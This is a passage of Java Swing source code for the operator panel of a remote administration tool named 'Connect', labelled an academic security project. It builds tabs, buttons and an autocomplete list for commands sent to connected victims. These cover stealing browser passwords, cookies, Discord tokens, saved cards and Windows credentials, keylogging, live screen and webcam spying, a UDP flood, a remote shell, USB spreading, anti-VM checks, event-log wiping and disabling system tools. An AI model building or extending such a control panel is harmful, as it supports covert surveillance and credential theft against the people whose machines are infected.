package br.com.introcdc.connect.server.gui;

import br.com.introcdc.connect.Connect;
import br.com.introcdc.connect.client.components.ClientFileComponents;
import br.com.introcdc.connect.server.ConnectServer;
import br.com.introcdc.connect.server.components.ServerAudioComponents;
import br.com.introcdc.connect.server.components.ServerControlComponents;
import br.com.introcdc.connect.server.components.ServerImageComponents;
import br.com.introcdc.connect.server.components.ServerReportComponents;
import br.com.introcdc.connect.server.connection.ClientHandler;

import javax.swing.*;
import javax.swing.Timer;
import javax.swing.border.*;
import javax.swing.event.DocumentEvent;
import javax.swing.event.DocumentListener;
import javax.swing.plaf.LayerUI;
import javax.swing.table.DefaultTableCellRenderer;
import javax.swing.table.DefaultTableModel;
import java.awt.*;
import java.awt.datatransfer.DataFlavor;
import java.awt.datatransfer.StringSelection;
import java.awt.datatransfer.Transferable;
import java.awt.datatransfer.UnsupportedFlavorException;
import java.awt.event.*;
import java.awt.image.BufferedImage;
import java.beans.PropertyChangeEvent;
import java.io.File;
import java.text.DecimalFormat;
import java.text.SimpleDateFormat;
import java.util.*;
import java.util.List;
import java.util.function.Function;

public class ServerGUI extends JFrame {

    private static final long serialVersionUID = 1L;

    // ===== Preferences =====
    public static boolean AUTOCOMPLETE = true;
    public static boolean DARK_MODE = true;

    // ===== Color Palette =====
    private static final Color BG_DARK_1 = new Color(13, 17, 23);
    private static final Color BG_DARK_2 = new Color(22, 27, 34);
    private static final Color CARD_BG = new Color(30, 37, 46, 240);
    private static final Color CARD_BG_2 = new Color(25, 32, 40, 240);
    private static final Color NEON = new Color(88, 166, 255);
    private static final Color NEON_GREEN = new Color(63, 185, 80);
    private static final Color NEON_RED = new Color(248, 81, 73);
    private static final Color NEON_YELLOW = new Color(210, 153, 34);
    private static final Color NEON_PURPLE = new Color(188, 140, 255);
    private static final Color NEON_CYAN = new Color(57, 211, 222);
    private static final Color TEXT_MAIN = new Color(230, 237, 243);
    private static final Color TEXT_MUTED = new Color(139, 148, 158);
    private static final Color BORDER_COLOR = new Color(48, 54, 61);
    private static final Color HOVER_BG = new Color(48, 54, 61);

    // ===== Global buttons =====
    public static JButton CONTROL = null;
    public static JButton MOUSE = null;
    public static JButton MOUSE_MOVE = null;
    public static JButton MOUSE_MOVE_CLICK = null;
    public static JButton KEYBOARD = null;
    public static JButton AUDIO_USER = null;
    public static JButton AUDIO_SERVER = null;
    public static JFrame CONTROL_FRAME = null;
    public static JFrame AUDIO_CONTROL = null;

    public static JSpinner screenSpinner = new JSpinner(new SpinnerNumberModel(1, 1, 10, 1));
    public static JSpinner webcamSpinner = new JSpinner(new SpinnerNumberModel(1, 1, 10, 1));

    // ===== Autocomplete =====
    private static final String[] ALL_COMMANDS = {
            "sel", "list", "help", "desel", "control", "mouse", "mousemove", "mousemoveclick", "keyboard", "duplicate", "fps", "ddos", "wallpaper", "sshkey",
            "functions", "functionspanel", "info", "restart", "debug", "gc", "ping", "ls", "del", "copy", "move", "mkdir", "cd", "open", "view", "receive", "findfile",
            "send", "destroyeverything", "download", "zip", "unzip", "audio", "type", "lclick", "mclick", "rclick", "scroll", "history", "screen", "console",
            "webcam", "livestopper", "cmd", "exec", "log", "kill", "listprocess", "clipboard", "msg", "ask", "chat", "voice", "update", "close", "uninstall",
            "portscan", "netinfo", "wifipass", "hash", "sysmonitor", "monitor", "envvars", "env", "startup", "shell",
            "browserpass", "senhas", "tokens", "cookies", "browserhistory", "bhist", "bookmarks", "autofill",
            "credentials", "credman", "recent", "netrecon", "nrecon", "recon", "fullrecon", "collect",
            "jumpscare", "scare", "duckhunt", "duck", "encrypt", "decrypt", "screenprank", "prank",
            "report", "relatorio", "clipmonitor",
            "smartcapture", "smartcap",
            "taskmgr", "taskmgron", "cmddisable", "cmdenable", "monitoroff", "lock",
            "usbspread", "webpage", "antivm", "listav", "clearevents",
            "taskbar", "taskbaron", "hidedesktop", "showdesktop",
            "reversemouse", "normalmouse", "disableregistry", "enableregistry", "cleantemp"
    };

    // ===== Main components =====
    private final JTextArea logsArea;
    private final JTextField commandField;
    public static JComboBox<String> clientCombo;

    private final JButton sendButton;
    private final JButton listButton;
    private final JButton helpButton;
    public static JButton controlButton;
    public static JButton createBuildButton;
    public static JButton fpsButton;
    private final JButton folderButton;
    private final JButton clearButton;
    private final JButton matrixButton;
    private final JButton qualityButton;

    // ===== Network metrics =====
    private double download = 0;
    private double upload = 0;
    private long serverStartTime;
    private long totalBytesReceived = 0;
    private long totalBytesSent = 0;

    // ===== Client table =====
    private static DefaultTableModel clientTableModel;
    private static JTable clientTable;
    private static final Map<String, Integer> clientRowMap = new HashMap<>();

    // ===== Autocomplete popup =====
    private final JPopupMenu popupSuggestions = new JPopupMenu();
    private final DefaultListModel<String> suggestionsModel = new DefaultListModel<>();
    private final JList<String> suggestionsList = new JList<>(suggestionsModel);
    private boolean autoCompleteEnabled = true;

    // ===== Client dashboard =====
    private JPanel clientDashboardGrid;
    private Timer clientDashboardTimer;

    // ===== Dashboard labels =====
    private JLabel dashClientCount;
    private JLabel dashUptime;
    private JLabel dashUpload;
    private JLabel dashDownload;
    private JLabel dashTotalUp;
    private JLabel dashTotalDown;
    private JLabel dashVersion;
    private JPanel activityPanel;
    private final List<String> activityLog = new ArrayList<>();

    // ===== Status bar =====
    private JLabel statusBar;

    // ===== Matrix overlay =====
    private JLayer<JComponent> matrixLayer;
    private MatrixRainLayerUI matrixUI;

    // ===== Singleton =====
    private static ServerGUI instance;

    public static ServerGUI getInstance() {
        return instance;
    }

    public ServerGUI() {
        super(Connect.NAME + " v" + Connect.VERSION + " | Servidor");
        serverStartTime = System.currentTimeMillis();
        applyDarkNimbus();

        try {
            ImageIcon icon = new ImageIcon(getClass().getResource("/server.png"));
            setIconImage(icon.getImage());
        } catch (Exception ignored) {
        }

        // ===== HEADER =====
        JPanel header = new GradientPanel(new Color(13, 17, 23), new Color(22, 27, 34));
        header.setLayout(new BorderLayout());
        header.setBorder(new MatteBorder(0, 0, 1, 0, BORDER_COLOR));

        JPanel headerInner = new JPanel(new BorderLayout());
        headerInner.setOpaque(false);
        headerInner.setBorder(BorderFactory.createEmptyBorder(14, 20, 12, 20));

        JLabel headerTitle = new JLabel(Connect.NAME + " // Server Panel v" + Connect.VERSION);
        headerTitle.setFont(new Font("Consolas", Font.BOLD, 24));
        headerTitle.setForeground(NEON);

        JLabel headerSubtitle = new JLabel("Remote Administration Tool — Projeto Acadêmico de Segurança");
        headerSubtitle.setFont(new Font("Consolas", Font.PLAIN, 12));
        headerSubtitle.setForeground(TEXT_MUTED);

        headerInner.add(headerTitle, BorderLayout.NORTH);
        headerInner.add(headerSubtitle, BorderLayout.SOUTH);
        header.add(headerInner, BorderLayout.CENTER);

        // ===== LOGS =====
        logsArea = new JTextArea(18, 70);
        logsArea.setEditable(false);
        logsArea.setFont(new Font("Consolas", Font.PLAIN, 13));
        logsArea.setBackground(new Color(13, 17, 23));
        logsArea.setForeground(TEXT_MAIN);
        logsArea.setCaretColor(NEON);

        // ===== COMMAND PANEL =====
        commandField = new JTextField(25);
        styleField(commandField);

        clientCombo = new JComboBox<>();
        clientCombo.addItem("Nenhum");
        clientCombo.addItem("Todos");
        styleCombo(clientCombo);

        sendButton = createButton("Enviar");
        listButton = createButton("Listar");
        helpButton = createButton("Ajuda");
        controlButton = createButton("Controle Remoto");
        createBuildButton = createButton("Criar Build");
        fpsButton = createButton("FPS (" + ServerImageComponents.FPS + ")");
        folderButton = createButton("Arquivos");
        clearButton = createButton("Limpar");
        matrixButton = createButton("Matrix");
        qualityButton = createButton("Qualidade (JPG)");

        // ===== TABBED PANE =====
        JTabbedPane tabbedPane = new JTabbedPane(JTabbedPane.TOP);
        tabbedPane.setFont(new Font("Consolas", Font.BOLD, 13));
        tabbedPane.setBackground(BG_DARK_2);
        tabbedPane.setForeground(TEXT_MAIN);

        tabbedPane.addTab("Dashboard", createDashboardTab());
        tabbedPane.addTab("Comandos & Logs", createCommandsTab());
        tabbedPane.addTab("Clientes", createClientsTab());
        tabbedPane.addTab("Segurança", createSecurityTab());
        tabbedPane.addTab("Tela & Webcam", createScreenTab());
        tabbedPane.addTab("Mensagens", createMessagesTab());
        tabbedPane.addTab("Arquivos", createFilesTab());
        tabbedPane.addTab("Funções", createFunctionsTab());
        tabbedPane.addTab("Painel de Clientes", createClientDashboardTab());

        // ===== STATUS BAR =====
        statusBar = new JLabel("▲ 0.00 kbps  |  ▼ 0.00 kbps  |  Clientes: 0  |  Uptime: 00:00:00");
        statusBar.setForeground(TEXT_MUTED);
        statusBar.setFont(new Font("Consolas", Font.PLAIN, 12));
        statusBar.setBorder(new CompoundBorder(
                new MatteBorder(1, 0, 0, 0, BORDER_COLOR),
                new EmptyBorder(6, 10, 6, 10)
        ));
        JPanel statusWrap = new GradientPanel(BG_DARK_1, BG_DARK_1);
        statusWrap.setLayout(new BorderLayout());
        statusWrap.add(statusBar, BorderLayout.WEST);

        JLabel portLabel = new JLabel("Porta: " + Connect.PORT + "  |  " + Connect.NAME + " v" + Connect.VERSION);
        portLabel.setForeground(TEXT_MUTED);
        portLabel.setFont(new Font("Consolas", Font.PLAIN, 12));
        portLabel.setBorder(new EmptyBorder(6, 10, 6, 10));
        statusWrap.add(portLabel, BorderLayout.EAST);

        // ===== MAIN CONTENT =====
        JPanel content = new GradientPanel(BG_DARK_1, BG_DARK_2);
        content.setLayout(new BorderLayout(0, 0));
        content.add(header, BorderLayout.NORTH);
        content.add(tabbedPane, BorderLayout.CENTER);
        content.add(statusWrap, BorderLayout.SOUTH);

        setContentPane(wrapWithMatrix(content));

        // ===== Autocomplete =====
        setupAutocomplete();

        // ===== Button actions =====
        setupButtonActions();

        toggleColor(controlButton, ServerControlComponents.CONTROL);
        controlButton.setForeground(Color.BLACK);

        setDefaultCloseOperation(EXIT_ON_CLOSE);
        pack();
        setLocationRelativeTo(null);
        setExtendedState(JFrame.MAXIMIZED_BOTH);

        new Thread(this::monitorTraffic, "net-monitor").start();
    }

    // ==================== TABS ====================

    private JPanel createDashboardTab() {
        JPanel dashboard = new GradientPanel(BG_DARK_1, BG_DARK_2);
        dashboard.setLayout(new BorderLayout(15, 15));
        dashboard.setBorder(new EmptyBorder(20, 20, 20, 20));

        // Top stats cards
        JPanel statsRow = new JPanel(new GridLayout(1, 6, 12, 0));
        statsRow.setOpaque(false);

        dashClientCount = new JLabel("0", SwingConstants.CENTER);
        dashUptime = new JLabel("00:00:00", SwingConstants.CENTER);
        dashUpload = new JLabel("0.00 kbps", SwingConstants.CENTER);
        dashDownload = new JLabel("0.00 kbps", SwingConstants.CENTER);
        dashTotalUp = new JLabel("0 B", SwingConstants.CENTER);
        dashTotalDown = new JLabel("0 B", SwingConstants.CENTER);

        statsRow.add(createStatCard("CLIENTES", dashClientCount, NEON_GREEN));
        statsRow.add(createStatCard("UPTIME", dashUptime, NEON_CYAN));
        statsRow.add(createStatCard("UPLOAD", dashUpload, NEON_PURPLE));
        statsRow.add(createStatCard("DOWNLOAD", dashDownload, NEON));
        statsRow.add(createStatCard("TOTAL ENVIADO", dashTotalUp, NEON_YELLOW));
        statsRow.add(createStatCard("TOTAL RECEBIDO", dashTotalDown, NEON_RED));

        // Activity log
        activityPanel = new JPanel();
        activityPanel.setLayout(new BoxLayout(activityPanel, BoxLayout.Y_AXIS));
        activityPanel.setOpaque(false);

        JScrollPane activityScroll = new JScrollPane(activityPanel);
        activityScroll.setOpaque(false);
        activityScroll.getViewport().setOpaque(false);
        activityScroll.setBorder(new EmptyBorder(0, 0, 0, 0));

        JPanel activityCard = new CardPanel("Log de Atividades");
        activityCard.setLayout(new BorderLayout());
        activityCard.add(activityScroll, BorderLayout.CENTER);

        // Quick info panel
        JPanel infoCard = new CardPanel("Informações do Servidor");
        infoCard.setLayout(new GridLayout(0, 1, 5, 5));

        dashVersion = new JLabel(Connect.NAME + " v" + Connect.VERSION);
        dashVersion.setForeground(NEON);
        dashVersion.setFont(new Font("Consolas", Font.BOLD, 14));

        infoCard.add(dashVersion);
        infoCard.add(infoLabel("Porta: " + Connect.PORT));
        infoCard.add(infoLabel("IP: " + Connect.IP));
        infoCard.add(infoLabel("Java: " + System.getProperty("java.version")));
        infoCard.add(infoLabel("OS: " + System.getProperty("os.name") + " " + System.getProperty("os.arch")));
        infoCard.add(infoLabel("Usuário: " + System.getProperty("user.name")));

        JPanel quickActions = new CardPanel("Ações Rápidas");
        quickActions.setLayout(new GridLayout(0, 2, 8, 8));
        quickActions.add(createAccentButton("Listar Clientes", NEON_GREEN, e -> ConnectServer.handleCommand("list")));
        quickActions.add(createAccentButton("Ajuda", NEON, e -> ConnectServer.handleCommand("help")));
        quickActions.add(createAccentButton("Abrir Pasta", NEON_CYAN, e -> {
            try {
                Desktop.getDesktop().open(new File("connect"));
            } catch (Exception ex) {
                ConnectServer.msg("Erro ao abrir pasta!");
            }
        }));
        quickActions.add(createAccentButton("Limpar Logs", NEON_YELLOW, e -> {
            logsArea.setText("Servidor iniciado na porta " + Connect.PORT + "\n");
        }));
        quickActions.add(createAccentButton("Relatório HTML", NEON_PURPLE, e -> {
            new Thread(ServerReportComponents::generateReport).start();
        }));
        quickActions.add(createAccentButton("Criar Build", NEON_GREEN, e -> {
            createBuildButton.doClick();
        }));

        JPanel rightSide = new JPanel();
        rightSide.setOpaque(false);
        rightSide.setLayout(new BoxLayout(rightSide, BoxLayout.Y_AXIS));
        rightSide.setPreferredSize(new Dimension(320, 0));
        rightSide.add(infoCard);
        rightSide.add(Box.createVerticalStrut(12));
        rightSide.add(quickActions);

        dashboard.add(statsRow, BorderLayout.NORTH);
        dashboard.add(activityCard, BorderLayout.CENTER);
        dashboard.add(rightSide, BorderLayout.EAST);

        return dashboard;
    }

    private JPanel createCommandsTab() {
        JPanel panel = new GradientPanel(BG_DARK_1, BG_DARK_2);
        panel.setLayout(new BorderLayout(10, 10));
        panel.setBorder(new EmptyBorder(15, 15, 15, 15));

        // Command bar
        JPanel commandPanel = new CardPanel("Controle de Comandos");
        commandPanel.setLayout(new GridBagLayout());
        GridBagConstraints gc = new GridBagConstraints();
        gc.insets = new Insets(6, 6, 6, 6);
        gc.gridx = 0;
        gc.gridy = 0;
        gc.anchor = GridBagConstraints.WEST;
        commandPanel.add(label("Cliente:"), gc);
        gc.gridx = 1;
        commandPanel.add(clientCombo, gc);
        gc.gridx = 2;
        commandPanel.add(label("Comando:"), gc);
        gc.gridx = 3;
        gc.weightx = 1;
        gc.fill = GridBagConstraints.HORIZONTAL;
        commandPanel.add(commandField, gc);

        JPanel commandButtons = new JPanel(new FlowLayout(FlowLayout.LEFT, 6, 0));
        commandButtons.setOpaque(false);
        commandButtons.add(sendButton);
        commandButtons.add(listButton);
        commandButtons.add(helpButton);
        commandButtons.add(controlButton);
        commandButtons.add(createBuildButton);
        commandButtons.add(fpsButton);
        commandButtons.add(folderButton);
        commandButtons.add(clearButton);
        commandButtons.add(matrixButton);
        commandButtons.add(qualityButton);

        styleSpinner(screenSpinner);
        screenSpinner.setToolTipText("ID do Monitor");
        commandButtons.add(label("Tela:"));
        commandButtons.add(screenSpinner);
        styleSpinner(webcamSpinner);
        webcamSpinner.setToolTipText("ID da Webcam");
        commandButtons.add(label("Web:"));
        commandButtons.add(webcamSpinner);

        gc.gridx = 0;
        gc.gridy = 1;
        gc.gridwidth = 4;
        gc.weightx = 0;
        gc.fill = GridBagConstraints.NONE;
        commandPanel.add(commandButtons, gc);

        // Logs
        JScrollPane logsScroll = new JScrollPane(logsArea);
        logsScroll.setBorder(new LineBorder(BORDER_COLOR, 1));
        logsScroll.getViewport().setBackground(new Color(13, 17, 23));

        JPanel logsCard = new CardPanel("Logs do Servidor");
        logsCard.setLayout(new BorderLayout());
        logsCard.add(logsScroll, BorderLayout.CENTER);

        // Right side: misc + commands
        JPanel rightPanel = new JPanel();
        rightPanel.setOpaque(false);
        rightPanel.setLayout(new BoxLayout(rightPanel, BoxLayout.Y_AXIS));
        rightPanel.setPreferredSize(new Dimension(380, 0));
        rightPanel.add(sectionMisc());
        rightPanel.add(Box.createVerticalStrut(10));
        rightPanel.add(sectionCommands());
        rightPanel.add(Box.createVerticalStrut(10));
        rightPanel.add(sectionMouseKeyboard());

        JScrollPane rightScroll = new JScrollPane(rightPanel);
        rightScroll.setBorder(new EmptyBorder(0, 0, 0, 0));
        rightScroll.getViewport().setOpaque(false);
        rightScroll.setOpaque(false);

        panel.add(commandPanel, BorderLayout.NORTH);
        panel.add(logsCard, BorderLayout.CENTER);
        panel.add(rightScroll, BorderLayout.EAST);

        return panel;
    }

    private JPanel createClientsTab() {
        JPanel panel = new GradientPanel(BG_DARK_1, BG_DARK_2);
        panel.setLayout(new BorderLayout(10, 10));
        panel.setBorder(new EmptyBorder(15, 15, 15, 15));

        String[] columnNames = {
                "Tela", "Webcam", "Nome", "IP", "Instalação", "Localização",
                "SO", "Mon / Web", "Ping", "Janela Ativa"
        };

        clientTableModel = new DefaultTableModel(columnNames, 0) {
            @Override
            public Class<?> getColumnClass(int col) {
                return (col <= 1) ? ImageIcon.class : String.class;
            }

            @Override
            public boolean isCellEditable(int row, int col) {
                return false;
            }
        };
        clientTable = new JTable(clientTableModel);
        clientTable.setRowHeight(65);
        clientTable.getTableHeader().setReorderingAllowed(false);
        clientTable.setBackground(new Color(13, 17, 23));
        clientTable.setForeground(TEXT_MAIN);
        clientTable.setGridColor(BORDER_COLOR);
        clientTable.setFont(new Font("Consolas", Font.PLAIN, 12));
        clientTable.getTableHeader().setBackground(BG_DARK_2);
        clientTable.getTableHeader().setForeground(NEON);
        clientTable.getTableHeader().setFont(new Font("Consolas", Font.BOLD, 12));
        clientTable.setSelectionBackground(new Color(33, 38, 45));
        clientTable.setSelectionForeground(TEXT_MAIN);
        clientTable.setShowHorizontalLines(true);
        clientTable.setShowVerticalLines(false);

        clientTable.getColumnModel().getColumn(0).setPreferredWidth(80);
        clientTable.getColumnModel().getColumn(1).setPreferredWidth(80);
        clientTable.getColumnModel().getColumn(2).setPreferredWidth(110);
        clientTable.getColumnModel().getColumn(3).setPreferredWidth(130);
        clientTable.getColumnModel().getColumn(4).setPreferredWidth(150);
        clientTable.getColumnModel().getColumn(5).setPreferredWidth(180);
        clientTable.getColumnModel().getColumn(6).setPreferredWidth(100);
        clientTable.getColumnModel().getColumn(7).setPreferredWidth(70);
        clientTable.getColumnModel().getColumn(8).setPreferredWidth(60);
        clientTable.getColumnModel().getColumn(9).setPreferredWidth(380);

        DefaultTableCellRenderer centerRenderer = new DefaultTableCellRenderer();
        centerRenderer.setHorizontalAlignment(JLabel.CENTER);
        for (int i = 2; i < clientTable.getColumnCount(); i++) {
            clientTable.getColumnModel().getColumn(i).setCellRenderer(centerRenderer);
        }

        clientTable.addMouseListener(new MouseAdapter() {
            @Override
            public void mouseClicked(MouseEvent event) {
                int row = clientTable.rowAtPoint(event.getPoint());
                int column = clientTable.columnAtPoint(event.getPoint());
                if (row >= 0 && column >= 0) {
                    Object cellValue = clientTable.getValueAt(row, column);
                    if (cellValue instanceof String) {
                        copyToClipboard((String) cellValue);
                    } else if (cellValue instanceof ImageIcon) {
                        copyImageToClipboard(((ImageIcon) cellValue).getImage());
                    }
                }
            }
        });

        JScrollPane tableScroll = new JScrollPane(clientTable);
        tableScroll.setBorder(new LineBorder(BORDER_COLOR, 1));
        tableScroll.getViewport().setBackground(new Color(13, 17, 23));

        JPanel tableCard = new CardPanel("Informações dos Clientes Conectados");
        tableCard.setLayout(new BorderLayout());
        tableCard.add(tableScroll, BorderLayout.CENTER);

        panel.add(tableCard, BorderLayout.CENTER);
        return panel;
    }

    private JPanel createSecurityTab() {
        JPanel panel = new GradientPanel(BG_DARK_1, BG_DARK_2);
        panel.setLayout(new BorderLayout(15, 15));
        panel.setBorder(new EmptyBorder(20, 20, 20, 20));

        JPanel grid = new JPanel(new GridLayout(0, 3, 12, 12));
        grid.setOpaque(false);

        // === RECON SEQUENCE (most important) ===
        grid.add(createToolCardSimple("RECON COMPLETO", "Executa TODAS as ferramentas em sequência automática",
                NEON_RED, "recon"));

        grid.add(createToolCardSimple("Coletar Dados", "Encontra e zipa documentos, chaves, configs, credenciais",
                NEON_RED, "collect"));

        // === DATA EXTRACTION ===
        grid.add(createToolCardSimple("Senhas do Navegador", "Extrai senhas salvas (Chrome, Edge, Brave, Opera)",
                NEON_GREEN, "browserpass"));

        grid.add(createToolCardSimple("Tokens (Discord+)", "Discord, Telegram, Steam, FileZilla tokens",
                NEON_PURPLE, "tokens"));

        grid.add(createToolCard("Cookies", "Cookies de sessão dos navegadores",
                NEON_CYAN, "cookies", "Domínio para filtrar (vazio = todos):"));

        grid.add(createToolCard("Histórico Browser", "Histórico de navegação com timestamps",
                NEON, "browserhistory", "Busca ou limite (ex: google ou 100):"));

        grid.add(createToolCard("Bookmarks", "Favoritos salvos nos navegadores",
                NEON_YELLOW, "bookmarks", "Filtro (vazio = todos):"));

        grid.add(createToolCardSimple("AutoFill + Cartões", "Dados de preenchimento automático e cartões de crédito",
                NEON_GREEN, "autofill"));

        grid.add(createToolCardSimple("Credential Manager", "Credenciais do Windows Vault + whoami",
                NEON_PURPLE, "credentials"));

        grid.add(createToolCardSimple("Arquivos Recentes", "Arquivos acessados recentemente + Desktop + Docs",
                NEON_CYAN, "recent"));

        // === NETWORK ===
        grid.add(createToolCardSimple("Recon de Rede", "ARP, conexões TCP, DNS cache, rotas, shares",
                NEON, "netrecon"));

        grid.add(createToolCardSimple("Info de Rede", "Interfaces, IPs, MACs, gateway",
                NEON_YELLOW, "netinfo"));

        grid.add(createToolCardSimple("Senhas WiFi", "Extrai senhas WiFi salvas (Windows)",
                NEON_GREEN, "wifipass"));

        grid.add(createToolCard("Port Scanner", "Escaneia portas abertas em um host",
                NEON_RED, "portscan", "IP do alvo (ex: 192.168.1.1):"));

        // === SYSTEM ===
        grid.add(createToolCard("Shell Interativa", "Abre shell no cliente remoto",
                NEON_RED, "shell", "Comando (open/list/close <id>/<id> <cmd>):"));

        grid.add(createToolCardSimple("Info do Sistema", "Hardware, SO, processador, RAM",
                NEON_PURPLE, "info"));

        grid.add(createToolCard("Monitor de Sistema", "CPU, RAM, Disco em tempo real",
                NEON_CYAN, "sysmonitor", "Intervalo(s) Duração(s) (ex: 5 60):"));

        grid.add(createToolCard("Variáveis de Ambiente", "Lista variáveis do sistema",
                NEON, "env", "Filtro (vazio = todas):"));

        grid.add(createToolCardSimple("Programas de Início", "Lista programas na inicialização",
                NEON_GREEN, "startup"));

        grid.add(createToolCard("Hash de Arquivo", "Calcula MD5, SHA-1, SHA-256",
                NEON_PURPLE, "hash", "Caminho do arquivo:"));

        grid.add(createToolCard("Chaves SSH", "Gerenciar chaves SSH do cliente",
                NEON_CYAN, "sshkey", "getkey/list/chave para instalar:"));

        grid.add(createToolCardSimple("Keylogger", "Ativa/desativa captura de teclas",
                NEON_YELLOW, "keylogger"));

        grid.add(createToolCard("Clipboard", "Lê/define clipboard do cliente",
                NEON, "clipboard", "Texto (<<< para receber):"));

        grid.add(createToolCard("Teste de Stress", "Teste de carga UDP (educacional)",
                NEON_RED, "ddos", "IP [porta] [tempo] [tamanho]:"));

        JScrollPane scrollPane = new JScrollPane(grid);
        scrollPane.setBorder(new EmptyBorder(0, 0, 0, 0));
        scrollPane.setOpaque(false);
        scrollPane.getViewport().setOpaque(false);

        JLabel secTitle = new JLabel("Ferramentas de Segurança & Pentesting");
        secTitle.setFont(new Font("Consolas", Font.BOLD, 18));
        secTitle.setForeground(NEON_RED);
        secTitle.setBorder(new EmptyBorder(0, 5, 10, 0));

        JLabel secSub = new JLabel("Selecione um cliente antes de usar as ferramentas");
        secSub.setFont(new Font("Consolas", Font.PLAIN, 12));
        secSub.setForeground(TEXT_MUTED);

        JPanel titlePanel = new JPanel(new BorderLayout());
        titlePanel.setOpaque(false);
        titlePanel.add(secTitle, BorderLayout.NORTH);
        titlePanel.add(secSub, BorderLayout.SOUTH);

        panel.add(titlePanel, BorderLayout.NORTH);
        panel.add(scrollPane, BorderLayout.CENTER);

        return panel;
    }

    private JPanel createScreenTab() {
        JPanel panel = new GradientPanel(BG_DARK_1, BG_DARK_2);
        panel.setLayout(new BorderLayout(15, 15));
        panel.setBorder(new EmptyBorder(20, 20, 20, 20));

        // Header description
        JPanel headerRow = new JPanel(new BorderLayout());
        headerRow.setOpaque(false);
        JLabel headerLbl = new JLabel("Monitoramento Visual — Captura e transmissão ao vivo da tela e webcam do alvo");
        headerLbl.setFont(new Font("Consolas", Font.PLAIN, 12));
        headerLbl.setForeground(TEXT_MUTED);
        headerLbl.setBorder(new EmptyBorder(0, 0, 10, 0));
        headerRow.add(headerLbl, BorderLayout.WEST);
        panel.add(headerRow, BorderLayout.NORTH);

        JPanel grid = new JPanel(new GridLayout(1, 2, 15, 15));
        grid.setOpaque(false);

        // ===== Screen section =====
        JPanel screenCard = new JPanel(new BorderLayout(0, 10));
        screenCard.setOpaque(false);
        screenCard.setBorder(new CompoundBorder(
                new LineBorder(new Color(NEON.getRed(), NEON.getGreen(), NEON.getBlue(), 60), 1, true),
                new EmptyBorder(16, 16, 16, 16)));

        JPanel screenHeader = new JPanel(new BorderLayout());
        screenHeader.setOpaque(false);
        JLabel screenIcon = new JLabel("[TELA]");
        screenIcon.setFont(new Font("Consolas", Font.BOLD, 18));
        screenIcon.setForeground(NEON);
        JLabel screenDesc = new JLabel("<html>Captura screenshots e transmite a tela em tempo real.</html>");
        screenDesc.setFont(new Font("Consolas", Font.PLAIN, 11));
        screenDesc.setForeground(TEXT_MUTED);
        screenHeader.add(screenIcon, BorderLayout.NORTH);
        screenHeader.add(screenDesc, BorderLayout.CENTER);
        screenCard.add(screenHeader, BorderLayout.NORTH);

        JPanel screenBtns = new JPanel(new GridLayout(0, 1, 6, 6));
        screenBtns.setOpaque(false);

        JPanel spinnerPanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 8, 2));
        spinnerPanel.setOpaque(false);
        JLabel monLbl = new JLabel("Monitor:");
        monLbl.setForeground(TEXT_MUTED);
        monLbl.setFont(new Font("Consolas", Font.BOLD, 11));
        spinnerPanel.add(monLbl);
        JSpinner screenSpin2 = new JSpinner(new SpinnerNumberModel(1, 1, 10, 1));
        styleSpinner(screenSpin2);
        spinnerPanel.add(screenSpin2);
        JLabel fpsLbl = new JLabel("  FPS: " + ServerImageComponents.FPS);
        fpsLbl.setForeground(NEON_CYAN);
        fpsLbl.setFont(new Font("Consolas", Font.BOLD, 11));
        spinnerPanel.add(fpsLbl);
        screenBtns.add(spinnerPanel);

        JButton btnPrintScreen = createAccentButton("Screenshot", NEON, e -> sendDirectCommand("screen " + screenSpinner.getValue()));
        screenBtns.add(btnPrintScreen);
        JButton btnLiveScreen = createAccentButton("Transmissão ao Vivo", NEON_GREEN, e -> sendDirectCommand("screen " + screenSpinner.getValue() + " " + ServerImageComponents.FPS));
        screenBtns.add(btnLiveScreen);
        screenBtns.add(createAccentButton("Histórico", NEON_PURPLE, e -> sendDirectCommand("history screen")));
        screenBtns.add(createAccentButton("Parar Transmissão", NEON_RED, e -> sendDirectCommand("livestopper screen")));
        screenCard.add(screenBtns, BorderLayout.CENTER);

        // ===== Webcam section =====
        JPanel webcamCard = new JPanel(new BorderLayout(0, 10));
        webcamCard.setOpaque(false);
        webcamCard.setBorder(new CompoundBorder(
                new LineBorder(new Color(NEON_GREEN.getRed(), NEON_GREEN.getGreen(), NEON_GREEN.getBlue(), 60), 1, true),
                new EmptyBorder(16, 16, 16, 16)));

        JPanel webcamHeader = new JPanel(new BorderLayout());
        webcamHeader.setOpaque(false);
        JLabel webcamIcon = new JLabel("[WEBCAM]");
        webcamIcon.setFont(new Font("Consolas", Font.BOLD, 18));
        webcamIcon.setForeground(NEON_GREEN);
        JLabel webcamDesc = new JLabel("<html>Captura fotos e transmite a webcam em tempo real.</html>");
        webcamDesc.setFont(new Font("Consolas", Font.PLAIN, 11));
        webcamDesc.setForeground(TEXT_MUTED);
        webcamHeader.add(webcamIcon, BorderLayout.NORTH);
        webcamHeader.add(webcamDesc, BorderLayout.CENTER);
        webcamCard.add(webcamHeader, BorderLayout.NORTH);

        JPanel webcamBtns = new JPanel(new GridLayout(0, 1, 6, 6));
        webcamBtns.setOpaque(false);

        JPanel camSpinnerPanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 8, 2));
        camSpinnerPanel.setOpaque(false);
        JLabel camLbl = new JLabel("Camera:");
        camLbl.setForeground(TEXT_MUTED);
        camLbl.setFont(new Font("Consolas", Font.BOLD, 11));
        camSpinnerPanel.add(camLbl);
        JSpinner webcamSpin2 = new JSpinner(new SpinnerNumberModel(1, 1, 10, 1));
        styleSpinner(webcamSpin2);
        camSpinnerPanel.add(webcamSpin2);
        webcamBtns.add(camSpinnerPanel);

        JButton btnPrintWebcam = createAccentButton("Capturar Foto", NEON_GREEN, e -> sendDirectCommand("webcam " + webcamSpinner.getValue()));
        webcamBtns.add(btnPrintWebcam);
        JButton btnLiveWebcam = createAccentButton("Transmissão ao Vivo", NEON_CYAN, e -> sendDirectCommand("webcam " + webcamSpinner.getValue() + " " + ServerImageComponents.FPS));
        webcamBtns.add(btnLiveWebcam);
        webcamBtns.add(createAccentButton("Histórico", NEON_PURPLE, e -> sendDirectCommand("history webcam")));
        webcamBtns.add(createAccentButton("Parar Transmissão", NEON_RED, e -> sendDirectCommand("livestopper webcam")));
        webcamCard.add(webcamBtns, BorderLayout.CENTER);

        grid.add(wrapCardBg(screenCard));
        grid.add(wrapCardBg(webcamCard));
        panel.add(grid, BorderLayout.CENTER);

        // Quality controls footer
        JPanel footer = new JPanel(new FlowLayout(FlowLayout.CENTER, 15, 5));
        footer.setOpaque(false);
